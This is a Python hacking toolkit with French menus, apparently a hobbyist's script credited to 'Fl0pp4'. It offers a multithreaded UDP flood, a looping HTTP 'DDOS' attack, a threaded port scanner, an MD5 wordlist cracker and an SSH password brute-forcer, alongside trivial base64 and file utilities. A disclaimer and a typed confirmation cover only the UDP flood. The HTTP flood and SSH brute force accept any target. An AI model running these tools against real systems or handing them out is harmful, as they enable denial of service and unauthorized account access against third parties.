#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import socket
import threading
import time
import random
import os
import sys
import ipaddress
import string
import hashlib
import base64
import requests
import paramiko
from queue import Queue

# Variables globales pour le contrôle du flood
stop_flood = False
packet_count = 0

def print_intro():
    """Affiche l'intro ASCII art"""
    print("""
                                                                                                                                                                                
                                                                                                                                                                                
                                                                                                                                                                                
                                                                           MMWWWMM                                                                                              
                                                 MWWWWWWWWWWWWWWWWWWWWMWWMWWMMWMM                                                                                               
                                              MWWWWM          MWMWMMMMMMMM                                                                                                      
                                             WWMM           WWWW                                                                                                                
                                           MWW           MMWWW            MWWWW     MWMMWW MMM                                                   WWMM                           
                                           MMW          WWWWM            WWWWW    MWWWW     MM                                                 WWWWW                            
                                           MMM         WWWWW            WWWW     MWWM       WW                                              MMWWWW                              
                                            MWMMM    xWWWWW           MWWWW    WWWWM       MWM                                            MMWWWMM                               
                                                 WMMWMWWWMMMMWMMN    MWWM    MWWWWM       WWWM                                          WWWMWWWM                                
                                                   MWWWM   WWW     WWWWW    MWWWW        WWWW    NMMWMWMM        NWMMMWMMM           MMM MMWWW                                
                                                  MWWWW   MMW    MMWWWW    WWWWW        WWWMM  MWWWWMMMWWM      MWWWMMMMWMW       WMWM  MWWWM                                   
                                                 WWWWM    MM    MWWWWM    MWWWM        WWWWM  WWWWMW   MWM     WWWWM   WWWW    MMMMM   MWWWW                                    
                                               MWWWW           MWWWW    MWWWWM       KWWWMM  NWWWW    MWWW   MWWWM    MWWWW  MMMM     MWWW   MMM                                
                                              WWWWW           MWWMN    MMMWWM       MWWMW   MWWMM    WWWW  MWWWWW    MWWWM MWWMMMMMMWWWWWWWWMWM                                
                                            WWWWW            MWWM   MMMM MWM       WWWM   MMWWM    WWWWW MMMWWWW   MMWWWMMMM       MWWW                                         
                                          WWWWM             MWWX  MMMM   MWM     MWWM    MMWWM   WMWWWWMMMMWWWW   MWWWWMMMN       MWWMM                                         
                               MMM    MWWWWWM               MWMMMMMM     MWM  MMMWM     MWWWMM MMWWWMMM WWWWMMM WWWWWWM         MMWWMN                                          
                                MMMMMMWWM                    MWMM         MMMMMMM     MWWWW  MMWWM     MWWM  MMWWW             MMMMMMM                                          
                                                                                     WWWWM            WWWM                                                                     
                                                                                   MWWWM            MWWWM                                                                       
                                                                                  MMWWW           MWWWW                                                                         
                                                                                 MWWW            MWWWW                                                                          
                                                                               MWWWM            WWWWW                                                                           
                                                                              MMWWW           MMMWWM                                                           Made By Fl0pp4, The tool is for educational purposes only. Do not use it for illegal activities.                                                             
                                                                                                                                                                                
                                                                                                                                                                                
                                                                                                                                                                                
""")

def clear_screen():
    """Efface l'écran du terminal"""
    os.system('cls' if os.name == 'nt' else 'clear')

def get_local_gateway():
    """Tente de déterminer l'adresse de la passerelle par défaut"""
    try:
        # Lecture de la table de routage (simplifié)
        gateways = {
            '192.168.1.1': 0.3,  # Probabilité
            '192.168.0.1': 0.2,
            '10.0.0.1': 0.15,
            '192.168.2.1': 0.1,
        }
        # Choix basé sur une heuristique simple
        return random.choices(list(gateways.keys()), weights=list(gateways.values()))[0]
    except Exception:
        return "192.168.1.1"  # Valeur par défaut


def ddos_attack(url):
    while True:
        try:
            response = requests.get(url)
            print(f"Attacking {url} - Status Code: {response.status_code}")
        except requests.exceptions.RequestException as e:
            print(f"Error attacking {url}: {e}")
        time.sleep(0.1)


def hash_cracker(hash_value, wordlist):
    try:
        with open(wordlist, 'r', encoding='utf-8', errors='ignore') as file:
            for line in file:
                word = line.strip()
                if hashlib.md5(word.encode()).hexdigest() == hash_value:
                    print(f"Hash cracked: {word}")
                    return
        print("Hash not found in wordlist")
    except FileNotFoundError:
        print("Fichier de wordlist introuvable")


def base64_encode(text):
    encoded_bytes = base64.b64encode(text.encode('utf-8'))
    encoded_str = encoded_bytes.decode('utf-8')
    print(f"Base64 encoded: {encoded_str}")


def base64_decode(encoded_text):
    try:
        decoded_bytes = base64.b64decode(encoded_text.encode('utf-8'))
        decoded_str = decoded_bytes.decode('utf-8')
        print(f"Base64 decoded: {decoded_str}")
    except Exception as e:
        print(f"Erreur de décodage Base64 : {e}")


def ssh_brute_force(target, username, password_list):
    for password in password_list:
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(target, username=username, password=password)
            print(f"SSH login successful with password: {password}")
            ssh.close()
            return
        except paramiko.AuthenticationException:
            print(f"SSH login failed with password: {password}")
        except paramiko.SSHException as sshException:
            print(f"Unable to establish SSH connection: {sshException}")
        except Exception as e:
            print(f"Exception in connecting: {e}")


def generate_random_string(length):
    letters = string.ascii_letters + string.digits
    return ''.join(random.choice(letters) for i in range(length))


def create_directory():
    dir_name = generate_random_string(10)
    os.makedirs(dir_name, exist_ok=True)
    print(f"Directory '{dir_name}' created")


def list_files():
    print("Liste des fichiers dans le dossier courant:")
    for root, dirs, files in os.walk('.'):
        for file in files:
            print(file)


def delete_file():
    file_name = input("Enter the file name to delete: ")
    if os.path.exists(file_name):
        os.remove(file_name)
        print(f"File '{file_name}' deleted")
    else:
        print(f"File '{file_name}' not found")


def udp_flood(target_ip, target_port, thread_id, packet_size=1024):
    """Fonction de flood UDP exécutée dans un thread"""
    global packet_count
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(1)
        while not stop_flood:
            try:
                # Création de données aléatoires
                data = bytes([random.randint(0, 255) for _ in range(packet_size)])
                # Envoi du paquet
                sock.sendto(data, (target_ip, target_port))
                packet_count += 1
                # Petite pause pour ne pas saturer complètement
                time.sleep(0.001)
            except Exception:
                # Ignorer les erreurs de socket pendant le flood
                pass
        sock.close()
    except Exception as e:
        print(f"Erreur dans le thread {thread_id}: {e}")

def start_udp_flood():
    """Démarre le flood UDP avec plusieurs threads"""
    global stop_flood, packet_count
    # Demande de confirmation
    confirmation = input("AVERTISSEMENT: Cet outil est strictement réservé aux tests de sécurité sur votre propre équipement réseau personnel.\nToute utilisation sur des réseaux tiers sans autorisation écrite préalable constitue une infraction pénale.\n\nPour continuer, tapez 'Je confirme tester mon propre réseau': ")
    if confirmation != "Je confirme tester mon propre réseau":
        print("Confirmation incorrecte. Opération annulée.")
        input("Appuyez sur Entrée pour continuer...")
        return

    # Récupération des paramètres
    default_ip = get_local_gateway()
    target_ip = input(f"Adresse IP cible (par défaut: {default_ip}): ") or default_ip
    try:
        ipaddress.ip_address(target_ip)  # Validation de l'IP
    except ValueError:
        print("Adresse IP invalide.")
        input("Appuyez sur Entrée pour continuer...")
        return

    target_port = input("Port cible (par défaut: 80): ") or "80"
    try:
        target_port = int(target_port)
        if not (1 <= target_port <= 65535):
            raise ValueError
    except ValueError:
        print("Port invalide. Doit être un nombre entre 1 et 65535.")
        input("Appuyez sur Entrée pour continuer...")
        return

    num_threads = input("Nombre de threads (par défaut: 10): ") or "10"
    try:
        num_threads = int(num_threads)
        if num_threads <= 0:
            raise ValueError
    except ValueError:
        print("Nombre de threads invalide. Doit être un nombre positif.")
        input("Appuyez sur Entrée pour continuer...")
        return

    # Démarrage du flood
    stop_flood = False
    packet_count = 0
    print(f"\nDémarrage du flood UDP vers {target_ip}:{target_port} avec {num_threads} threads.")
    print("Appuyez sur 'q' puis Entrée pour arrêter.\n")

    # Création des threads
    threads = []
    for i in range(num_threads):
        thread = threading.Thread(target=udp_flood, args=(target_ip, target_port, i))
        thread.daemon = True
        thread.start()
        threads.append(thread)

    # Thread pour afficher le compteur
    def counter_thread():
        last_count = 0
        while not stop_flood:
            try:
                current_count = packet_count
                packets_per_sec = current_count - last_count
                print(f"\rPaquets envoyés: {current_count} | Vitesse: {packets_per_sec} paquets/sec", end="")
                last_count = current_count
                time.sleep(1)
            except KeyboardInterrupt:
                break

    counter = threading.Thread(target=counter_thread)
    counter.daemon = True
    counter.start()

    # Attente de l'arrêt
    try:
        while not stop_flood:
            user_input = input()
            if user_input.lower() == 'q':
                stop_flood = True
                print("\nArrêt du flood...")
                break
    except KeyboardInterrupt:
        stop_flood = True
        print("\nArrêt du flood...")

    # Attendre que tous les threads se terminent
    for thread in threads:
        thread.join(timeout=1)

    print(f"\nFlood terminé. Total de paquets envoyés: {packet_count}")
    input("Appuyez sur Entrée pour continuer...")

def scan_ports():
    """Scan des ports d'une IP cible (avec threads)"""
    default_ip = get_local_gateway()
    target = input(f"Adresse IP à scanner (par défaut: {default_ip}): ") or default_ip

    try:
        ipaddress.ip_address(target)
    except ValueError:
        print("Adresse IP invalide.")
        input("Appuyez sur Entrée pour continuer...")
        return

    port_range = input("Plage de ports (ex: 1-1024) (par défaut: 1-1024): ") or "1-1024"
    try:
        if '-' in port_range:
            start_port, end_port = map(int, port_range.split('-', 1))
        else:
            start_port = 1
            end_port = int(port_range)
        if start_port < 1 or end_port > 65535 or start_port > end_port:
            raise ValueError
    except ValueError:
        print("Plage de ports invalide.")
        input("Appuyez sur Entrée pour continuer...")
        return

    try:
        num_threads = int(input("Nombre de threads pour le scan (par défaut: 100): ") or "100")
        if num_threads <= 0:
            raise ValueError
    except ValueError:
        print("Nombre de threads invalide.")
        input("Appuyez sur Entrée pour continuer...")
        return

    print(f"\nScan de {target} sur les ports {start_port}-{end_port} avec {num_threads} threads...")

    q = Queue()
    open_ports = []
    lock = threading.Lock()

    def worker():
        while True:
            port = q.get()
            if port is None:
                break
            try:
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                    s.settimeout(0.5)
                    if s.connect_ex((target, port)) == 0:
                        with lock:
                            open_ports.append(port)
            except Exception:
                pass
            finally:
                q.task_done()

    # Enqueue ports
    for port in range(start_port, end_port + 1):
        q.put(port)

    threads = []
    for _ in range(min(num_threads, (end_port - start_port + 1))):
        t = threading.Thread(target=worker)
        t.daemon = True
        t.start()
        threads.append(t)

    try:
        q.join()
    except KeyboardInterrupt:
        print('\nScan interrompu par l\'utilisateur.')

    # Stop workers
    for _ in threads:
        q.put(None)
    for t in threads:
        t.join(timeout=0.1)

    open_ports.sort()
    print(f"\nScan terminé. Ports ouverts ({len(open_ports)}):")
    for p in open_ports:
        print(f" - {p}")

    input("Appuyez sur Entrée pour continuer...")


def scan_ports_custom(target, ports):
    print(f"Scanning {target} for open ports...")
    for port in ports:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((target, port))
            if result == 0:
                print(f"Port {port} is open")
            sock.close()
        except Exception:
            print(f"Erreur sur le port {port}")


def fl0pp4script_menu():
    while True:
        clear_screen()
        print_intro()
        print("=== Menu Fl0pp4Script ===")
        print("1) Attack DDOS HTTP")
        print("2) Port Scanner")
        print("3) Hash Cracker")
        print("4) Base64 Encode")
        print("5) Base64 Decode")
        print("6) Create Directory")
        print("7) List Files")
        print("8) Delete File")
        print("9) SSH Brute Force")
        print("0) Retour au menu principal")

        choice = input("Entrez le numéro de l'option: ")
        if choice == "1":
            url = input("Enter the URL to attack: ")
            ddos_attack(url)
        elif choice == "2":
            target = input("Enter the target IP: ")
            ports = list(map(int, input("Enter the ports to scan (comma-separated): ").split(',')))
            scan_ports_custom(target, ports)
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "3":
            hash_value = input("Enter the hash value: ")
            wordlist = input("Enter the path to the wordlist: ")
            hash_cracker(hash_value, wordlist)
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "4":
            text = input("Enter the text to encode: ")
            base64_encode(text)
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "5":
            encoded_text = input("Enter the encoded text: ")
            base64_decode(encoded_text)
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "6":
            create_directory()
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "7":
            list_files()
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "8":
            delete_file()
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "9":
            target = input("Enter the target IP: ")
            username = input("Enter the username: ")
            password_list = input("Enter the path to the password list: ").splitlines()
            ssh_brute_force(target, username, password_list)
            input("Appuyez sur Entrée pour continuer...")
        elif choice == "0":
            break
        else:
            print("Choix invalide.")
            time.sleep(1)


def main_menu():
    while True:
        clear_screen()
        print_intro()
        print("Options:")
        print("1) Démarrer flood UDP")
        print("2) Scanner les ports d'une IP")
        print("3) Menu Fl0pp4Script")
        print("4) Quitter")

        choice = input("Choix (1-4): ")
        if choice == '1':
            start_udp_flood()
        elif choice == '2':
            scan_ports()
        elif choice == '3':
            fl0pp4script_menu()
        elif choice == '4':
            print('Au revoir.')
            break
        else:
            print('Choix invalide.')
            time.sleep(1)

if __name__ == '__main__':
    try:
        main_menu()
    except KeyboardInterrupt:
        print('\nInterrompu. Sortie.')
